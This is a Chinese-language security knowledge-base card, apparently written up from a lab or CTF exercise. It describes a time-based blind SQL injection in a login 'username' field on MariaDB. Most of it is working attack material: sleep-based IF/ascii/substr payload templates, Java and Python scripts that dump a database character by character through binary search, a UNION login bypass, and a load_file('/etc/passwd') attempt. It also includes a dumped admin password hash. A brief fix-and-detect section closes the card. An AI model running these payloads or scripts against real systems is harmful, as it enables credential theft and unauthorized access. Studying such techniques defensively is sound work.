---
id: web-generic-sqli-if-ascii-substr-sleep-time-blind-java-binary-search
title: 登录 username 注入点用 `'||IF((SELECT ascii(substr(expr,c,1)))>N,sleep(t),1)#` 做时间盲注：`||` 当 OR，Java 客户端二分 ASCII 逐字符 dump MariaDB（version/database/information_schema/表数据）
type: scenario
domain: web
path: web/generic/sqli
technique: sqli-if-ascii-substr-sleep-time-blind-binary-search
tags:
- sqli
- mysql
- mariadb
- time-blind
- sleep
- if
- ascii
- substr
- binary-search
- information-schema
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1333
  verified_at: '2026-12-16T21:47:45+08:00'
  notes: 已对照原文代码与 4 张截图核对：'||sleep(10)# 延时确认、IF((SELECT ascii(substr(expr,%d,1)))%c%d,SLEEP(%d),1)# 模板、Java blindBoolean 纳秒计时与 blindString low=10/high=126 二分、version()=10.1.37-MariaDB、database()=flitebackend、@@hostname、@@datadir=/var/lib/mysql/、information_schema 枚举 users(id,username,password)/devices(id,ip)、admin 的 5f4dcc3b5aa765d61d8327deb882cf99=md5(password)、' order by 1/2# 列数判断、' union all select '47bce5c74f589f4867dbd57e9ca9f808'# 登录成功（temperature 73）、私网过滤子查询得 104.196.12.98、load_file 失败，均与原文一致。无来源 URL/作者/文章 ID/赛事名，domain 与 path 首段一致（web/generic/sqli），affected_versions 未设正确（原文无版本声明），dedup 自命中 1 条，related 为其他应用的时间盲注卡，本条独有的 || 当 OR 模板 + Java 二分 + MariaDB 侦察与既有通用时间盲注流程差异成立，判 new 成立。
url: /docs/web/generic/sqli/web-generic-sqli-if-ascii-substr-sleep-time-blind-java-binary-search/
draft: false
kb_aliases:
- '''||sleep(10)# 时间盲注确认'
- '''||IF(...SLEEP(100),1)# 模板'
- Java 二分法时间盲注脚本
- '|| 当作 OR 的时间盲注'
- MariaDB 时间盲注 information_schema
- ascii(substr()) 逐字符 sleep oracle
---

## 一句话结论

登录接口的 `username` 参数被单引号字符串拼接进 SQL 查询，且响应只返回「Invalid username or password」与「Unknown」两种错误信息（无回显）；在 `username` 中提交 `'||sleep(10)#` 可观察到 10 秒延迟确认注入，随后用模板 `'||(IF((SELECT ascii(substr(<表达式>,{1},1))){op}{N},SLEEP({t}),1))#` 把条件真假编码为响应时间，自写 Java 客户端以二分查找逐字符提取：`version()`=10.1.37-MariaDB、`database()`=flitebackend、`@@hostname`、`@@datadir=/var/lib/mysql/`，再经 `information_schema.tables/columns` 枚举 `users(id,username,password)`、`devices(id,ip)` 并 dump 数据（admin 的 md5 密码 `5f4dcc3b5aa765d61d8327deb882cf99` = md5('password')）；还能 `' union all select '<md5>'#` 绕过登录。

## 原理

- **注入位置**：后端把 `username` 直接拼进 SQL（原文推断形如 `SELECT username, password FROM users WHERE username='<username>' and ...`）。`'` 闭合字符串后，`||` 在 MySQL/MariaDB 中是逻辑 OR 运算符，`#` 注释掉剩余语句。
- **时间 oracle**：`IF(cond, SLEEP(t), 1)` 在条件为真时睡眠 t 秒、为假立即返回 1；拼接进 WHERE 后整体布尔值不重要（结果都是查询无行/登录失败），差别体现在响应耗时上——大于阈值即条件为真。`'||sleep(10)#` 是验证注入与延时的最小 payload。
- **字符提取**：`ascii(substr(expr, c, 1))` 取表达式第 c 个字符的 ASCII 码，`= / > / <` 与猜测值 N 比较；不要 out-of-band 就能通过多次请求重建字符串。
- **二分法**：每字符 `low=10, high=126`，先试 `= mid` 命中则收下；否则测 `> mid` 收窄区间，最多 ~7 次请求/字符；用响应时间（纳秒差 / 毫秒）判断 true/false。
- **枚举顺序**：`version()`/`database()`/`@@hostname`/`@@datadir`（判断 MariaDB 版本与数据目录）→ `information_schema.tables where table_schema=database()` 按 `limit offset,1` 枚列表名 → `information_schema.columns` 枚列表 → 拖 `users` 的 username/password → `devices` 的 ip。
- **过滤条件注入**：可以整个 `WHERE` 子句都放进子查询——如 `substr(ip,1,2) not in ('24','25') and substr(ip,1,3) not in ('192','10.','198')` 把私网地址滤掉，子查询 `limit 0,1` 直接取到公网 IP `104.196.12.98`。
- **UNION 绕过登录**：`' union all select '47bce5c74f589f4867dbd57e9ca9f808'#` 把哈希常量当 `password` 列返回，`password` 参数随便给，登录成功返回 `{"temperature": 73, "success": true}`；另 `' or 1=1#` 不成功，`' order by 1#` 正常 / `' order by 2#` 报 Unknown 说明只有 1 列。
- **为什么只有时间差可用**：页面/响应体只区分两种错误消息，没有内容差异可做布尔；错误消息的差别（`Unknown` 表示 SQL 语法错误类，`Invalid username or password` 表示查询正常但无匹配）可辅助判断（`order by 2` 报 Unknown 推断列数）。

## 触发条件

- 注入点在单引号字符串上下文（`'||... #` 可闭合注释），数据库为 MySQL/MariaDB（支持 `||` 为 OR、`IF`、`SLEEP`、`substr`、`ascii`、`information_schema`）。
- 应用响应只给固定文案、无报错回显，但响应耗时可由客户端测量（网络稳定，sleep 秒数可设大一些以压过抖动）。
- 无需 FILE 权限也能列库/表/列；`load_file` 可能因 `secure_file_priv`/权限失败。
- 应用可被攻击者自由发请求（无需 App 原生环境，示例用自写 Java 客户端发加密后的 `username`）。

## 利用步骤

1. **确认注入**：`username='||sleep(10)#`（password 随意、cmd=getTemp）→ 响应 ~10 秒后才返回 `{"success":false,"error":"Invalid username or password"}`。
2. **构造时间布尔 oracle**：`'||(IF((SELECT ascii(substr(<expr>,{c},1))){op}{N},SLEEP(t),1))#`，`op` ∈ `= > <`。
3. **二分脚本**：对每个字符 `low=10, high=126`：先 `op='=' N=mid` 若延时真则收下；否则 `op='>' N=mid` 真→`low=mid`，假→`high=mid`，直至收敛。
4. **信息侦察**：取 `version()`（10.1.37-MariaDB）、`database()`（flitebackend）、`@@hostname`（容器 hostname）、`@@datadir`（/var/lib/mysql/）。
5. **表/列枚举**：`(SELECT ascii(substr(table_name,{c},1)) from information_schema.tables where table_schema=database() limit {off},1)` → devices、users；`column_name from information_schema.columns where table_name='users' and table_schema=database() limit {off},1` → id、username、password；devices → id、ip。
6. **拖数据**：`(SELECT ascii(substr(username,{c},1)) from users limit {off},1)` → admin；`password where username='admin'` → 32 位 md5（`5f4dcc3b5aa765d61d8327deb882cf99` = md5('password')）；`devices` 的 ip 列 + 子查询 `where substr(ip,...) not in (...)` 过滤私网后取到公网 IP。
7. **尝试读文件**：`'||(IF((SELECT ascii(substr(load_file('/etc/passwd'),{c},1)))>{N},SLEEP(t),1))#`（示例中未成功，可能无 FILE 权限）。
8. **登录绕过**：`username=' union all select '47bce5c74f589f4867dbd57e9ca9f808'#`、password 任意 → `{"temperature":73,"success":true}`，或用 admin/`password` 登录后发 `cmd`。

## PoC

```text
# 注入模板（原文）
'||(IF((SELECT ascii(substr(<expr>,{c},1))){op}{N},SLEEP({t}),1))#
{c}=字符下标  {op}='='|'>'|'<'  {N}=猜测 ASCII  {t}=睡眠秒数

# 确认
username = '||sleep(10)#
# 版本 / 库
'||(IF((SELECT ascii(substr(version(),{c},1)))>{N},SLEEP(5),1))#      # 10.1.37-MariaDB
'||(IF((SELECT ascii(substr(database(),{c},1)))>{N},SLEEP(5),1))#     # flitebackend
# 表 / 列
'||(IF((SELECT ascii(substr(table_name,{c},1)) from information_schema.tables where table_schema=database() limit {off},1)>{N},SLEEP(5),1))#
'||(IF((SELECT ascii(substr(column_name,{c},1)) from information_schema.columns where table_name='users' and table_schema=database() limit {off},1)>{N},SLEEP(5),1))#
# 数据
'||(IF((SELECT ascii(substr(password,{c},1)) from users where username='admin')>{N},SLEEP(5),1))#
# 登录绕过
username = ' union all select '47bce5c74f589f4867dbd57e9ca9f808'#   password = aaa
```

```java
// Java 时间盲注骨架（原文）
public static boolean blindBoolean(String payload) throws Exception {
    long startTime = System.nanoTime();
    PayloadRequest.sendCommand(payload, "", "");   // 发加密后的请求（username=payload）
    long endTime = System.nanoTime();
    long timeElapsed = endTime - startTime;
    return (timeElapsed / 1000000) > PayloadRequest.TIME_TO_WAIT * 1000;
}

public static String blindString(String injection, int len) throws Exception {
    StringBuilder value = new StringBuilder("");
    for (int c = 1; c <= len; c++) {
        int low = 10, high = 126, ort = 0;
        while (low < high) {
            if (low - high == 1) ort = low + 1;
            else if (low - high == -1) ort = low;
            else ort = (low + high) / 2;
            String payload = String.format(injection, c, '=', ort, PayloadRequest.TIME_TO_WAIT);
            if (PayloadRequest.blindBoolean(payload)) { value.append((char) ort); break; }
            payload = String.format(injection, c, '>', ort, PayloadRequest.TIME_TO_WAIT);
            if (PayloadRequest.blindBoolean(payload)) low = ort; else high = ort;
        }
    }
    return value.toString();
}
// injection 例："'||(IF((SELECT ascii(substr(database(),%d,1)))%c%d,SLEEP(%d),1))#"
```

```python
# 最小 Python 等价（requests 版）
import requests, time
URL = "http://target/"
def q(payload):
    t = time.time()
    requests.post(URL, data={"d": encrypt({"username": payload, "password": "", "cmd": "getTemp"})}, timeout=30)
    return time.time() - t > 3
def dump(expr, off=0, length=30):
    s = ""
    for c in range(1, length + 1):
        lo, hi = 10, 126
        while lo < hi:
            mid = (lo + hi) // 2
            if q(f"'||(IF((SELECT ascii(substr({expr},{c},1)))={mid},SLEEP(5),1))#"):
                s += chr(mid); break
            if q(f"'||(IF((SELECT ascii(substr({expr},{c},1)))>{mid},SLEEP(5),1))#"):
                lo = mid
            else:
                hi = mid
        else:
            break
    return s
# dump("database()") -> flitebackend
# dump("(SELECT password FROM users WHERE username='admin')") -> 5f4dcc3b5aa765d61d8327deb882cf99
```

## 变体与关联

- **时间盲注流程既有卡**：[[web-generic-sqli-time-blind-if-sleep-intruder]]（if(条件,sleep(N),1) + Intruder 响应时间排序标准流程）、[[web-generic-sqli-cartesian-product-time-blind]]、[[web-generic-sqli-...time-blind]] 系列。
- **关联（同文前置）**：[[mobile-android-apk-aes-cbc-random-iv-prepend-request-protocol-replay]]（APK 硬编码 AES/CBC 密钥 + 随机 IV 前置协议还原，自写 Java 客户端——本文就是在这个自写客户端上发注入的）。
- **变体**：`||` 被过滤时可换 `or`；`substr` 被过滤可用 `mid(str,from,for)`/`right/left`；`SLEEP` 被禁可用 `BENCHMARK`/重查询/笛卡尔积；无 sleep 权限时可退回 `' order by` 报错推断列数；`UNION all select` 常量可直接伪造登录；错误消息差异（Unknown vs Invalid username or password）可辅助判断语法是否合法。
- **边界**：`sleep(N)` 太大易被超时/WAF 拦，太小受网络抖动影响；建议先测 `TIME_TO_WAIT` 基线；`load_file` 需 FILE 权限及 `secure_file_priv` 允许。

## 检测与防御

- **修复**：参数化查询/预编译（`username` 作为绑定参数），彻底消除字符串拼接；错误消息统一（不暴露 SQL 语法差异）；限制数据库账户权限。
- **检测**：请求参数中出现 `'||`、`sleep(`、`if(ascii(substr(`、`information_schema`、`union all select`；同一来源短时间大量相似请求、响应时间出现秒级尖峰；WAF 关键字规则 + 正态响应用时基线。
- **加固**：数据库层禁用 `SLEEP`/提权/限制 `load_file`（`secure_file_priv`）；对登录接口加频控与失败锁定。
